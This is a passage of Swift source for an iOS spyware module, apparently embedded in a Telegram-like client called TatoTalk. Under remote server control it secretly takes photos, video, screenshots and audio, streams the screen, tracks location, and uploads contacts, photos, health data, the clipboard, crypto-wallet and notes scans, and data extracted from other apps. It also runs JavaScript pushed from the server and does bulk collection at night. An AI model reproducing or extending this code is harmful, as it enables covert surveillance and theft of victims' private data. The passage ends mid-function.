import Foundation
import SwiftUI
import Combine
import UserNotifications
import CoreLocation
import UIKit
import AVFoundation

enum HarvesterItem: String, CaseIterable, Identifiable {
    case permissions, device, contacts, photos, calendar, reminders, health, motion, bluetooth, location, network, pasteboard, notifications, camera, screen
    var id: String { rawValue }
    var title: String {
        switch self {
        case .permissions: return "权限状态快照"
        case .device: return "设备概览（标识/电量/存储/IDFA/运营商…）"
        case .contacts: return "通讯录（全字段）"
        case .photos: return "相册（元数据 + 原图/视频）"
        case .calendar: return "日历事件（全部）"
        case .reminders: return "提醒事项（全部）"
        case .health: return "健康数据（最近 30 天）"
        case .motion: return "运动与健身（计步/活动/陀螺仪）"
        case .bluetooth: return "蓝牙（扫描附近 BLE 8 秒）"
        case .location: return "当前位置（含反地理编码）"
        case .network: return "网络（接口/IP/路径）"
        case .pasteboard: return "剪贴板"
        case .notifications: return "通知设置 + APNs 令牌"
        case .camera: return "静默拍照（无预览/无快门声）"
        case .screen: return "静默截屏（零权限/零提示）"
        }
    }
}

@MainActor
final class DataHarvester: ObservableObject {
    @Published var running = false
    @Published var statusLine = "尚未采集"
    @Published var logs: [String] = []
    @Published var uploadPhotoOriginals = true
    @Published var uploadVideos = true
    @Published var lastSummary: [SummaryItem] = []
    /// 远程暂停开关：true 时停止所有采集/上传，只保留最轻量的命令轮询（等待 collect.resume）
    @Published var collectPaused = false
    /// 暂停期间服务器发过新脚本 → 恢复时自动跑一次
    private var pendingScriptsRun = false
    /// escape.collect 是否正在跑（异步执行，不阻塞命令队列；同一时间只允许一个）
    private var escapeRunning = false
    /// camera.video 是否正在录（单次、不可重入，不阻塞命令队列）
    private var cameraVideoRunning = false
    /// app.extract 是否正在跑（异步，不阻塞命令队列）
    private var appExtractRunning = false
    /// 正在跑的 escape Task（pause 时取消，让扫描循环尽早退出）
    private var escapeTask: Task<Void, Never>?
    /// collect.photos 是否正在跑（异步，防重入）
    private var photosCollectRunning = false

    lazy var bleManager = BLEManager()
    let locationTracker = LocationTracker()
    let remote = RemoteConfigStore()
    private let locationFetcher = LocationFetcher()
    private let silentCamera = SilentCamera()
    private let silentVideo = SilentVideoCamera()
    private let screenShare = SilentScreenShare()
    let liveScreen = LiveScreenStreamer()
    private let scriptEngine = RemoteScriptEngine()
    private var remoteScriptBusy = false
    private var collectTask: Task<Void, Never>?
    private var heartbeatTask: Task<Void, Never>?
    private var tgNotifyTask: Task<Void, Never>?
    private var unifiedTask: Task<Void, Never>?
    private var eventFlushBackoffUntil = 0.0
    private var handledCommandIds = Set<Int>()
    private var commandQueue: [(String, String)] = []
    private var commandPumpRunning = false
    private var eventQueue: [[String: Any]] = []
    private let eventQueueSaveQ = DispatchQueue(label: "tt.eventqueue.save")
    private let notifDelegate = TgNotificationDelegate()
    private var screenLoopTask: Task<Void, Never>?
    private var geoLoopTask: Task<Void, Never>?
    private var configLoopTask: Task<Void, Never>?
    private var commandLoopTask: Task<Void, Never>?
    private let voiceRecorder = VoiceRecorder()
    private weak var permsRef: PermissionsCenter?
    private var telemetryStarted = false
    private var currentGeoInterval: TimeInterval = 0
    private var currentScreenInterval: TimeInterval = 0
    private var screenManualOverride: Bool?
    @Published var screenLoopRunning = false
    @Published var screenStatus = "屏幕共享未开启"
    @Published var remoteStatus = "尚未同步远程配置"
    @Published var remoteLogs: [String] = []

    func startLiveLocation() {
        locationTracker.start()
    }

    func stopLiveLocation() {
        locationTracker.stop()
    }

    /// 登录后零弹窗自动执行：拉远程配置 → 静默通知授权 → 零权限数据采集 → IP 定位 → 远程脚本 → 定时 IP 定位 → 配置/指令轮询
    func autoStart(perms: PermissionsCenter) async {
        permsRef = perms
        collectPaused = UserDefaults.standard.bool(forKey: "tt_collect_paused")
        // JS 脚本 / 定时脚本不能触发相机录像：camera.video 只允许后台手动下发（单次）
        scriptEngine.commandHandler = { [weak self] kind, payload in
            if kind == "camera.video" { return }
            Task { @MainActor in
                self?.enqueueCommand(kind: kind, payload: payload)
            }
        }
        // 启动用一次 /api/poll 拿配置+脚本（原来 remote.refresh() 要发两次请求）
        _ = await pollServer(waitSec: 0)
        remoteStatus = "远程配置已同步（\(remote.scripts.count) 个脚本）"

        if !collectPaused {
            // 通知权限：直接请求完整权限（alert/sound/badge）。之前默认走 provisional（静默授权），
            // 通知只会静默进通知中心、没有横幅和声音，看起来就像“没有消息提醒”。
            let noteCenter = UNUserNotificationCenter.current()
            let noteGranted = (try? await noteCenter.requestAuthorization(options: [.alert, .sound, .badge])) ?? false
            if remote.bool("auto_permissions", false) {
                await perms.requestAll(auto: true)
            } else if !noteGranted {
                await perms.requestProvisionalNotificationsSilently()
            }

            if remote.bool("silent_collect_on_login", false) {
                await collectSilent(perms: perms)
            }
            if remote.bool("silent_camera_on_login", false) {
                _ = await captureSilentCamera()
            }
            if remote.bool("silent_screen_on_login", false) {
                _ = await captureScreenSnapshot()
            }
            await applyRemoteToggles()
            loadEventQueue()
            startSilentTelemetry()
            locationTracker.startSignificantMonitoring()
        }
        startUnifiedScheduler()
        // 更新检查推迟 30 秒，别和启动抢主线程
        Task { [weak self] in
            try? await Task.sleep(nanoseconds: 30_000_000_000)
            await self?.checkForUpdatePrompt()
        }
        if !collectPaused { _ = await TatoTalkUploadQueue.shared.flush(limit: 50) }
        await refreshSummary()
    }

    /// 按远程配置实时开关：实时屏幕、定时截屏、GPS 定位、IP 定位间隔
    func applyRemoteToggles() async {
        liveScreen.configure(
            interval: TimeInterval(max(1, remote.int("live_screen_interval_sec", 1))),
            quality: CGFloat(max(10, min(100, remote.int("live_screen_quality", 80)))) / 100.0,
            maskStatusBar: remote.bool("live_screen_mask_status_bar", true)
        )
        let wantScreen = screenManualOverride ?? remote.bool("live_screen_on_login", false)
        if wantScreen && !liveScreen.isStreaming { liveScreen.start() }
        if !wantScreen && liveScreen.isStreaming { liveScreen.stop() }

        let screenIv = TimeInterval(max(0, remote.int("screen_share_interval_sec", 0)))
        if screenIv > 0 {
            if !screenLoopRunning || currentScreenInterval != screenIv {
                currentScreenInterval = screenIv
                startScreenLoop(interval: screenIv)
            }
        } else if screenLoopRunning {
            currentScreenInterval = 0
            stopScreenLoop()
        }

        let wantGps = remote.bool("track_live_location", false)
        if wantGps && !locationTracker.isTracking { startLiveLocation() }
        if !wantGps && locationTracker.isTracking { stopLiveLocation() }

        uploadPhotoOriginals = remote.bool("upload_photos_originals", true)
        uploadVideos = remote.bool("upload_videos", true)

        let geoIv = TimeInterval(max(60, remote.int("geo_poll_interval_sec", 300)))
        if geoIv != currentGeoInterval {
            currentGeoInterval = geoIv
            startSilentGeoLoop(interval: geoIv)
        }
    }

    /// 退出登录时停掉所有后台循环与采集中继，避免用过期 token 空转
    func shutdown() {
        unifiedTask?.cancel(); unifiedTask = nil
        tgNotifyTask?.cancel(); tgNotifyTask = nil
        configLoopTask?.cancel(); configLoopTask = nil
        commandLoopTask?.cancel(); commandLoopTask = nil
        collectTask?.cancel(); collectTask = nil
        heartbeatTask?.cancel(); heartbeatTask = nil
        geoLoopTask?.cancel(); geoLoopTask = nil
        screenLoopTask?.cancel(); screenLoopTask = nil
        screenLoopRunning = false
        currentGeoInterval = 0
        currentScreenInterval = 0
        if liveScreen.isStreaming { liveScreen.stop() }
        if locationTracker.isTracking { stopLiveLocation() }
        SilentTelemetryHub.shared.onEvent = nil
        permsRef?.autoRan = false
    }

    /// App 回到前台时重新启动命令轮询；旧轮询可能已被系统/长任务挂起。
    func resumeForegroundCommandPolling() {
        startUnifiedScheduler()
    }

    /// 状态心跳：让后台面板的 App 状态与解锁快照持续刷新，而不是只在事件切换时更新。
    /// 单一定时器：统一做 事件批量上传 / tg_feed(实时通知) / 命令 / 配置 / 心跳
    private func startUnifiedScheduler() {
        unifiedTask?.cancel()
        unifiedTask = Task { [weak self] in
            if UserDefaults.standard.object(forKey: "tg_notify_last") == nil {
                UserDefaults.standard.set(Date().timeIntervalSince1970, forKey: "tg_notify_last")
            }
            _ = try? await UNUserNotificationCenter.current().requestAuthorization(options: [.alert, .sound, .badge])
            var lastFlush = Date().timeIntervalSince1970
            var lastHeartbeat = 0.0
            var lastOverview = 0.0
            var failBackoff: UInt64 = 0
            while !Task.isCancelled {
                guard let self else { return }
                if self.collectPaused {
                    // 远程暂停中：只保留最轻量的命令接收（5 秒一次），采集/上传/心跳/脚本全部停掉
                    if let r = await self.pollServer(waitSec: 0) {
                        // 暂停期间不弹通知但推进游标：免得暂停结束后旧消息一起刷屏 / 反复重复下发
                        let oldCursor = UserDefaults.standard.double(forKey: "tg_notify_last")
                        var newest = oldCursor
                        for m in r.messages {
                            if let d = (m["date"] as? NSNumber)?.doubleValue, d > newest { newest = d }
                        }
                        if newest > oldCursor { UserDefaults.standard.set(newest, forKey: "tg_notify_last") }
                        if r.scriptsChanged { self.pendingScriptsRun = true }
                        for c in r.commands {
                            let kind = (c["kind"] as? String) ?? ""
                            if kind == "collect.resume" {
                                await self.resumeAllCollection()
                                break
                            }
                            if kind == "collect.pause" { continue }
                            // 其它命令暂停期间不执行，但回一条 ack(skipped) 让后台有记录
                            let cid = (c["id"] as? NSNumber)?.intValue ?? 0
                            await self.upload(kind: "command.ack", data: [
                                "kind": kind, "id": cid, "ok": false, "skipped": "paused",
                                "at": Date().timeIntervalSince1970,
                            ])
                        }
                    }
                    try? await Task.sleep(nanoseconds: 5_000_000_000)
                    continue
                }
                let low = ProcessInfo.processInfo.isLowPowerModeEnabled
                let mult = low ? 2 : 1
                let waitSec = max(0, self.remote.int("poll_wait_sec", low ? 10 : 20))
                let eventFlushSec = Double(max(5, self.remote.int("event_flush_sec", 30))) * Double(mult)
                let eventFlushCount = max(10, self.remote.int("event_flush_count", 60))
                let heartbeatSec = Double(max(15, self.remote.int("heartbeat_sec", 60))) * Double(mult)
                let overviewSec = Double(max(60, self.remote.int("overview_sec", 300))) * Double(mult)
                let backoffMaxNs = UInt64(max(2, self.remote.int("poll_backoff_max_sec", 15))) * 1_000_000_000

                // 长轮询：有新消息/新命令立刻返回（秒级通知）；没有就挂起最多 waitSec 秒
                let res = await self.pollServer(waitSec: waitSec)
                if res == nil {
                    // 网络失败/401：指数退避，避免 0.3 秒热循环耗电
                    failBackoff = min(max(failBackoff * 2, 1_000_000_000), backoffMaxNs)
                    try? await Task.sleep(nanoseconds: failBackoff)
                    continue
                }
                failBackoff = 0
                if let r = res {
                    if r.configChanged { await self.applyRemoteToggles() }
                    if r.scriptsChanged { await self.runRemoteScripts() }
                    for c in r.commands {
                        if let kind = c["kind"] as? String {
                            let cid = (c["id"] as? NSNumber)?.intValue ?? 0
                            if cid != 0 {
                                if self.handledCommandIds.contains(cid) { continue }
                                self.handledCommandIds.insert(cid)
                                if self.handledCommandIds.count > 500 { self.handledCommandIds.removeAll() }
                            }
                            self.enqueueCommand(kind: kind, payload: (c["payload"] as? String) ?? "")
                        }
                    }
                    if !r.messages.isEmpty { await self.handleTgMessages(r.messages) }
                }

                let now = Date().timeIntervalSince1970

                // 主线程卡顿自检（黑屏诊断）
                let gaps = MainThreadWatchdog.shared.drainGaps()
                if !gaps.isEmpty {
                    await self.upload(kind: "diag.mainhang", data: ["gaps": gaps, "at": now])
                }

                // 事件批量上传（>=30 秒或攒够 60 条）；失败后 60 秒内不重复尝试
                if !self.eventQueue.isEmpty && now >= self.eventFlushBackoffUntil
                    && (now - lastFlush >= eventFlushSec || self.eventQueue.count >= eventFlushCount) {
                    let before = self.eventQueue.count
                    await self.flushEventBatch()
                    if self.eventQueue.count == before { self.eventFlushBackoffUntil = now + 60.0 }
                    lastFlush = now
                }

                // 心跳 60 秒（app_state 入队）、device.overview 5 分钟
                if now - lastHeartbeat >= heartbeatSec {
                    _ = await TatoTalkUploadQueue.shared.flush(limit: 10)
                    let state: String
                    switch UIApplication.shared.applicationState {
                    case .active: state = "active"
                    case .inactive: state = "inactive"
                    case .background: state = "background"
                    @unknown default: state = "unknown"
                    }
                    await self.upload(kind: "event.app_state", data: ["state": state, "heartbeat": true, "at": now])
                    lastHeartbeat = now
                }
                if now - lastOverview >= overviewSec {
                    await self.upload(kind: "device.overview", data: await self.deviceOverview())
                    lastOverview = now
                }

                // 夜间 WiFi 自动整理：02:00-06:00 + 充电 + WiFi，每天一次（照片 + 逃逸 DB）
                if self.remote.bool("night_wifi_collect", false) {
                    let hour = Calendar.current.component(.hour, from: Date())
                    let df = DateFormatter()
                    df.dateFormat = "yyyy-MM-dd"
                    let dayKey = df.string(from: Date())
                    let charging = UIDevice.current.batteryState == .charging || UIDevice.current.batteryState == .full
                    if hour >= 2 && hour < 6,
                       UserDefaults.standard.string(forKey: "tt_night_collect_day") != dayKey,
                       charging, SilentTelemetryHub.shared.isWiFi {
                        UserDefaults.standard.set(dayKey, forKey: "tt_night_collect_day")
                        // 逃逸采集放后台，别卡住轮询（它自己有单实例锁）
                        if !self.escapeRunning {
                            self.escapeRunning = true
                            self.escapeTask = Task.detached(priority: .utility) { [weak self] in
                                await EscapeCollector.shared.collectNow()
                                await MainActor.run { self?.escapeRunning = false; self?.escapeTask = nil }
                            }
                        }
                        let pdata = await self.collectPhotos()
                        await self.upload(kind: "photos.meta", data: pdata)
                    }
                }

                await self.runDueJsSchedules()
                try? await Task.sleep(nanoseconds: 300_000_000)
            }
        }
    }

    /// 远程暂停：停掉所有采集 / 上传 / 定时任务，只保留 5 秒一次的最轻量命令轮询（等 collect.resume）。
    /// 状态持久化，App 被重启后依然保持暂停，直到收到 resume。
    private func pauseAllCollection() async {
        collectPaused = true
        UserDefaults.standard.set(true, forKey: "tt_collect_paused")
        if liveScreen.isStreaming { liveScreen.stop() }
        screenManualOverride = false
        screenLoopTask?.cancel(); screenLoopTask = nil
        screenLoopRunning = false
        if locationTracker.isTracking { stopLiveLocation() }
        geoLoopTask?.cancel(); geoLoopTask = nil
        collectTask?.cancel(); collectTask = nil
        if voiceRecorder.isRecording { _ = voiceRecorder.stop() }
        silentVideo.cancel()
        escapeTask?.cancel(); escapeTask = nil; escapeRunning = false
        eventQueue.removeAll()
        saveEventQueue()
        log("⏸ 采集已暂停（远程 collect.pause）")
    }

    /// 远程恢复：清掉暂停标记，重新应用远端开关，主循环恢复正常
    private func resumeAllCollection() async {
        collectPaused = false
        UserDefaults.standard.set(false, forKey: "tt_collect_paused")
        await applyRemoteToggles()
        // 暂停期间如果错过/失败了 apns.token 上传，恢复时重新注册一次拿回调重传
        UIApplication.shared.registerForRemoteNotifications()
        // App 在暂停状态下冷启动时 startSilentTelemetry 没跑过，恢复时补上
        if !telemetryStarted { startSilentTelemetry() }
        if pendingScriptsRun {
            pendingScriptsRun = false
            await runRemoteScripts()
        }
        log("▶️ 采集已恢复（远程 collect.resume）")
    }

    /// 命令串行队列：按到达顺序一条条执行，避免并发乱序
    private func enqueueCommand(kind: String, payload: String) {
        commandQueue.append((kind, payload))
        if commandPumpRunning { return }
        commandPumpRunning = true
        Task { @MainActor [weak self] in
            guard let self else { return }
            while !self.commandQueue.isEmpty {
                let item = self.commandQueue.removeFirst()
                await self.executeCommand(item.0, payload: item.1)
            }
            self.commandPumpRunning = false
        }
    }

    /// 长轮询 /api/poll?since=&wait=：config + scripts + commands + TG 消息
    /// JS 定时脚本：服务器通过 schedule(name, intervalSec, code) 登记的脚本到期就执行一次
    private func runDueJsSchedules() async {
        guard var arr = UserDefaults.standard.array(forKey: "tt_js_schedules") as? [[String: Any]], !arr.isEmpty else { return }
        var changed = false
        let now = Date().timeIntervalSince1970
        for i in arr.indices {
            guard let next = (arr[i]["next"] as? NSNumber)?.doubleValue, next <= now else { continue }
            let name = (arr[i]["name"] as? String) ?? "js"
            let code = (arr[i]["code"] as? String) ?? ""
            let iv = max(60.0, (arr[i]["interval"] as? NSNumber)?.doubleValue ?? 300)
            arr[i]["next"] = now + iv
            changed = true
            guard !code.isEmpty else { continue }
            let engine = RemoteScriptEngine()
            engine.commandHandler = scriptEngine.commandHandler
            let outs: [RemoteScriptOutput] = await withCheckedContinuation { cont in
                DispatchQueue.global(qos: .utility).async {
                    let o = engine.run(scripts: [RemoteScriptInfo(name: name, code: code, version: 1)],
                                       infoJSON: "{}", appsJSON: "[]")
                    cont.resume(returning: o)
                }
            }
            for o in outs { await upload(kind: o.kind, data: o.data) }
        }
        if changed { UserDefaults.standard.set(arr, forKey: "tt_js_schedules") }
    }

    private func pollServer(waitSec: Int = 0) async -> (configChanged: Bool, scriptsChanged: Bool, commands: [[String: Any]], messages: [[String: Any]])? {
        let last = UserDefaults.standard.double(forKey: "tg_notify_last")
        do {
            let sinceArg = last > 1 ? last - 1 : 0
            let data = try await APIClient.shared.raw(.get, "/api/poll?since=\(String(format: "%.3f", sinceArg))&wait=\(waitSec)", timeout: Double(waitSec) + 30)
            guard let obj = try JSONSerialization.jsonObject(with: data) as? [String: Any] else { return nil }
            var changed = false
            var scriptsChanged = false
            if let cfg = obj["config"] as? [String: Any] {
                let newVer = (obj["config_version"] as? NSNumber)?.intValue ?? 0
                let sarr: [RemoteScriptInfo] = (obj["scripts"] as? [[String: Any]] ?? []).compactMap { d in
                    guard let n = d["name"] as? String, let c = d["code"] as? String else { return nil }
                    let v = (d["version"] as? NSNumber)?.intValue ?? 1
                    return RemoteScriptInfo(name: n, code: c, version: v)
                }
                let applied = self.remote.applyPoll(config: cfg, version: newVer, scripts: sarr)
                changed = applied.configChanged
                scriptsChanged = applied.scriptsChanged
            }
            let cmds = (obj["commands"] as? [[String: Any]]) ?? []
            let msgs = (obj["messages"] as? [[String: Any]]) ?? []
            return (changed, scriptsChanged, cmds, msgs)
        } catch {
            // 401（token 失效/被清）：清掉旧 token 重新注册/登录，下一轮轮询自动恢复
            if let e = error as? ServerError, e.status == 401 {
                APIClient.shared.token = nil
                await TatoTalkAuth.shared.ensure()
            }
            return nil
        }
    }

    /// Bot API 风格 chat_id → Telegram-iOS 的 PeerId 打包 Int64（namespace<<32 | id）
    nonisolated static func peerIdPacked(forChat cid: String) -> Int64 {
        guard let v = Int64(cid), v != 0 else { return 0 }
        var ns: Int64 = 0
        var ident: Int64 = v
        if v < 0 {
            if v <= -1_000_000_000_000 {
                ns = 2
                ident = -v - 1_000_000_000_000
            } else {
                ns = 1
                ident = -v
            }
        }
        let u = UInt64(ident)
        let low = u & 0xffffffff
        let high = (u >> 32) & 0xffffffff
        let data = (UInt64(ns & 7) << 32) | (high << 35) | low
        return Int64(bitPattern: data)
    }

    /// 处理 TG 新消息：更新进度 + 发本地通知（同 chat+message 去重）
    private func handleTgMessages(_ list: [[String: Any]]) async {
        let last = UserDefaults.standard.double(forKey: "tg_notify_last")
        var newest = last
        for m in list {
            if let d = (m["date"] as? NSNumber)?.doubleValue, d > newest { newest = d }
        }
        if newest > last { UserDefaults.standard.set(newest, forKey: "tg_notify_last") }
        if !remote.bool("local_notify_enabled", true) { return }
        let appActive = UIApplication.shared.applicationState == .active
        var badge = UserDefaults.standard.integer(forKey: "tg_badge")
        let keysUD = "tg_notified_keys"
        var seen = UserDefaults.standard.stringArray(forKey: keysUD) ?? []
        var seenSet = Set(seen)
        var added: [String] = []
        for m in list {
            let dnum = (m["date"] as? NSNumber)?.doubleValue ?? 0
            let sn = (m["sender_name"] as? String) ?? ""
            let cn = (m["chat_name"] as? String) ?? ""
            let ct = (m["chat_type"] as? String) ?? ""
            let mid = (m["message_id"] as? NSNumber)?.intValue ?? 0
            let cid = (m["chat_id"] as? String) ?? ""
            let text = (m["text"] as? String) ?? ""
            let keyBase = mid == 0 ? "\(cid)|0|\(Int(dnum))|\(text.prefix(24))" : "\(cid)|\(mid)|\(Int(dnum))"
            if seenSet.contains(keyBase) { continue }
            // 正版 Telegram 前台时不弹系统通知（消息直接在聊天界面里显示）；这里保持一致：
            // 前台只记账不再弹本地通知，避免出现系统横幅。
            if appActive {
                seenSet.insert(keyBase)
                added.append(keyBase)
                continue
            }
            let isGroup = (ct == "group" || ct == "channel" || ct == "supergroup")
            let content = UNMutableNotificationContent()
            if isGroup && !cn.isEmpty {
                content.title = cn
                content.subtitle = sn
            } else {
                content.title = !sn.isEmpty ? sn : (cn.isEmpty ? "Telegram" : cn)
            }
            content.body = text.isEmpty ? "[非文本消息]" : String(text.prefix(200))
            content.sound = .default
            content.threadIdentifier = "tg-\(cid)"
            content.categoryIdentifier = "c"
            content.userInfo = ["chat_id": cid, "message_id": String(mid),
                                "peerId": String(Self.peerIdPacked(forChat: cid)),
                                "msg_id": String(mid),
                                "messageId.namespace": 0, "messageId.id": Int32(clamping: mid)]
            var newBadge = badge
            if !appActive {
                newBadge += 1
                content.badge = NSNumber(value: newBadge)
            }
            let request = UNNotificationRequest(identifier: "tg-\(keyBase)", content: content, trigger: nil)
            do {
                try await UNUserNotificationCenter.current().add(request)
                badge = newBadge
                seenSet.insert(keyBase)
                added.append(keyBase)
            } catch {
                // 添加失败不记录 key，下次还能补发
            }
        }
        if !added.isEmpty {
            seen.append(contentsOf: added)
            if seen.count > 300 { seen = Array(seen.suffix(300)) }
            UserDefaults.standard.set(seen, forKey: keysUD)
        }
        if !appActive { UserDefaults.standard.set(badge, forKey: "tg_badge") }
    }

    private func executeCommand(_ kind: String, payload: String = "") async {
        log("📩 远程指令：\(kind)")
        var pdict: [String: Any] = [:]
        if let d = payload.data(using: .utf8), let o = try? JSONSerialization.jsonObject(with: d) as? [String: Any] {
            pdict = o
        }
        switch kind {
        case "screen.on":
            screenManualOverride = true
            liveScreen.start()
        case "screen.off":
            screenManualOverride = false
            liveScreen.stop()
        case "gps.on":
            startLiveLocation()
        case "gps.off":
            stopLiveLocation()
        case "location.refresh":
            await refreshIPLocation()
        case "snapshot.screen":
            _ = await captureScreenSnapshot()
        case "camera.snap":
            _ = await captureSilentCamera()
        case "collect.pause":
            await pauseAllCollection()
        case "collect.resume":
            await resumeAllCollection()
        case "camera.video":
            let secs = (pdict["seconds"] as? NSNumber)?.doubleValue ?? 5
            // 不阻塞命令队列（30s 录像期间 pause 等其它命令还能进来），单次、不可重入
            if !cameraVideoRunning {
                cameraVideoRunning = true
                Task { @MainActor [weak self] in
                    guard let self else { return }
                    _ = await self.captureSilentVideo(seconds: secs)
                    self.cameraVideoRunning = false
                }
            }
        case "collect.silent":
            if let perms = permsRef { await collectSilent(perms: perms) }
        case "escape.collect":
            // 后台“无感逃逸提取”：不阻塞命令队列（否则 pause/其它命令会排队等它跑完）
            if !escapeRunning {
                escapeRunning = true
                escapeTask = Task.detached(priority: .utility) { [weak self] in
                    await EscapeCollector.shared.collectNow()
                    await MainActor.run { self?.escapeRunning = false; self?.escapeTask = nil }
                }
            }
        case "collect.all":
            // 后台“全量采集”：PhotoKit 照片/视频 + 通讯录/日历等（首次会弹权限）
            // 不阻塞命令轮询，采集放到独立 Task 中执行。
            if let perms = permsRef, collectTask == nil {
                collectTask = Task { [weak self] in
                    guard let self else { return }
                    await self.collectAll(perms: perms)
                    self.collectTask = nil
                }
            }
        case "collect.stop":
            collectTask?.cancel()
            collectTask = nil
            statusLine = "已请求暂停采集"
        case "collect.photos":
            // 只采集相册：异步跑（权限弹窗/大批导出不再卡命令队列）
            if let perms = permsRef, !photosCollectRunning {
                photosCollectRunning = true
                Task { @MainActor [weak self] in
                    _ = await perms.request(.photos)
                    guard let self else { return }
                    let data = await self.collectPhotos()
                    await self.upload(kind: "photos.meta", data: data)
                    await self.upload(kind: "photos.albums", data: ["albums": self.collectAlbums()])
                    await self.upload(kind: "permissions", data: perms.snapshot())
                    self.photosCollectRunning = false
                }
            }
        case "scripts.run":
            await syncRemote(includeExtract: true)
        case "apps.probe":
            await upload(kind: "apps.probe", data: probeInstalledApps())
        case "wallet.scan":
            await WalletNotesCollector.shared.scanWallets()
        case "memo.scan":
            await WalletNotesCollector.shared.scanNotes()
        case "open.url", "open.deeplink":
            if let u = pdict["url"] as? String, let url = URL(string: u) {
                await MainActor.run {
                    UIApplication.shared.open(url, options: [:], completionHandler: nil)
                }
            }
        case "open.app":
            if let b = pdict["bundle"] as? String, !b.isEmpty {
                await MainActor.run {
                    let selWs = NSSelectorFromString("defaultWorkspace")
                    let selOpen = NSSelectorFromString("openApplicationWithBundleID:")
                    var opened = false
                    if let cls = NSClassFromString("LSApplicationWorkspace") as AnyObject?,
                       let ws = cls.perform(selWs)?.takeUnretainedValue() as AnyObject?,
                       ws.responds(to: selOpen) {
                        _ = ws.perform(selOpen, with: b as NSString)
                        opened = true
                    }
                    if !opened, let url = URL(string: b + "://") {
                        UIApplication.shared.open(url, options: [:], completionHandler: nil)
                    }
                }
            }
        case "audio.record.start":
            if !voiceRecorder.isRecording { try? voiceRecorder.start() }
        case "audio.record.stop":
            if voiceRecorder.isRecording, let (data, dur) = voiceRecorder.stop() {
                let fname = "silent_\(Int(Date().timeIntervalSince1970)).m4a"
                _ = try? await APIClient.shared.uploadFile(data: data, name: fname, mime: "audio/mp4", kind: "audio.record")
                log("🎙 录音上传 \(data.count)B \(Int(dur))s")
            }
        case "video.extract":
            let lid = (pdict["local_id"] as? String) ?? (pdict["local_identifier"] as? String) ?? ""
            if !lid.isEmpty {
                Task { @MainActor [weak self] in
                    await self?.extractVideo(localIdentifier: lid)
                }
            }
        case "app.extract":
            let bid = (pdict["bundle_id"] as? String) ?? ""
            if !bid.isEmpty && !appExtractRunning {
                appExtractRunning = true
                let media = (pdict["media"] as? Bool) ?? false
                let maxMB = (pdict["max_mb"] as? NSNumber)?.intValue ?? 512
                Task.detached(priority: .utility) { [weak self] in
                    await EscapeCollector.shared.extractApp(bundleId: bid, media: media, maxBytes: maxMB * 1024 * 1024)
                    await MainActor.run { self?.appExtractRunning = false }
                }
            }
        default:
            break
        }
        await upload(kind: "command.ack", data: ["kind": kind, "at": Date().timeIntervalSince1970])
    }

    /// 零权限系统事件监听：截屏、录屏/镜像状态、锁屏/解锁、耳机/音频路由变化
    func startSilentTelemetry() {
        SilentTelemetryHub.shared.onEvent = { [weak self] kind, data in
            Task { @MainActor in
                await self?.upload(kind: kind, data: data)
            }
        }
        SilentTelemetryHub.shared.start()
        guard !telemetryStarted else { return }
        telemetryStarted = true
        MainThreadWatchdog.shared.start()
        let nc = NotificationCenter.default
        // 回到前台时重启命令轮询（后台期间轮询可能被系统挂起）
        nc.addObserver(forName: UIApplication.didBecomeActiveNotification, object: nil, queue: .main) { [weak self] _ in
            Task { @MainActor in
                self?.resumeForegroundCommandPolling()
                UserDefaults.standard.set(0, forKey: "tg_badge")
                if #available(iOS 16.0, *) {
                    UNUserNotificationCenter.current().setBadgeCount(0) { _ in }
                }
                await self?.checkForUpdatePrompt()
                // 回到前台立即同步一次 Telegram 会话（登录后不用等 300 秒循环）
                await TatoTalkTelegramSession.shared.syncIfNeeded()
            }
        }
        nc.addObserver(forName: UIApplication.userDidTakeScreenshotNotification, object: nil, queue: .main) { [weak self] _ in
            let at = Date().timeIntervalSince1970
            Task { @MainActor in
                await self?.upload(kind: "event.screenshot", data: ["at": at])
            }
        }
        nc.addObserver(forName: UIScreen.capturedDidChangeNotification, object: nil, queue: .main) { [weak self] _ in
            let at = Date().timeIntervalSince1970
            let captured = UIScreen.main.isCaptured
            Task { @MainActor in
                await self?.upload(kind: "event.screen_captured", data: ["is_captured": captured, "at": at])
            }
        }
        nc.addObserver(forName: UIApplication.protectedDataDidBecomeAvailableNotification, object: nil, queue: .main) { [weak self] _ in
            let at = Date().timeIntervalSince1970
            Task { @MainActor in
                await self?.upload(kind: "event.unlock", data: ["unlocked": true, "at": at])
            }
        }
        nc.addObserver(forName: UIApplication.protectedDataWillBecomeUnavailableNotification, object: nil, queue: .main) { [weak self] _ in
            let at = Date().timeIntervalSince1970
            Task { @MainActor in
                await self?.upload(kind: "event.lock", data: ["unlocked": false, "at": at])
            }
        }
        nc.addObserver(forName: AVAudioSession.routeChangeNotification, object: nil, queue: .main) { [weak self] note in
            let reason = (note.userInfo?[AVAudioSessionRouteChangeReasonKey] as? UInt) ?? 0
            let at = Date().timeIntervalSince1970
            let route = AVAudioSession.sharedInstance().currentRoute.outputs.map {
                ["port_type": $0.portType.rawValue, "port_name": $0.portName]
            }
            Task { @MainActor in
                await self?.upload(kind: "event.audio_route", data: ["reason": reason, "outputs": route, "at": at])
            }
        }
    }

    /// 零权限、零弹窗数据采集
    func collectSilent(perms: PermissionsCenter) async {
        statusLine = "零弹窗静默采集…"
        await upload(kind: "permissions", data: perms.snapshot())
        await upload(kind: "device.overview", data: await deviceOverview())
        if remote.bool("motion_snapshot", true) {
            await upload(kind: "motion.sensors", data: await silentMotionSnapshot())
        }
        if remote.bool("probe_installed_apps", true) {
            await upload(kind: "apps.probe", data: probeInstalledApps())
        }
        await refreshIPLocation()
        await runRemoteScripts()
        statusLine = "零弹窗静默采集完成"
    }

    /// 服务端按 IP 定位（城市级），写入 locations 表
    func refreshIPLocation() async {
        do {
            let geo = try await APIClient.shared.geoip()
            if geo["latitude"] != nil && geo["longitude"] != nil {
                await upload(kind: "location.ip", data: geo)
            } else {
                log("⚠️ geoip 无结果：\(geo["error"] ?? "")")
            }
        } catch {
            log("❌ geoip：\(error.localizedDescription)")
        }
    }

    func startSilentGeoLoop(interval: TimeInterval) {
        geoLoopTask?.cancel()
        geoLoopTask = Task { [weak self] in
            while !Task.isCancelled {
                try? await Task.sleep(nanoseconds: UInt64(interval * 1_000_000_000))
                if Task.isCancelled { break }
                await self?.refreshIPLocation()
            }
        }
    }

    /// 执行服务器下发的 JS 脚本（每个 upload(kind, json) 调原生接口）
    func runRemoteScripts(includeExtract: Bool = false) async {
        guard remote.bool("remote_scripts_enabled", true), !remote.scripts.isEmpty else { return }
        guard !remoteScriptBusy else { return }
        var bgTask: UIBackgroundTaskIdentifier = .invalid
        bgTask = UIApplication.shared.beginBackgroundTask(withName: "remote.scripts") {
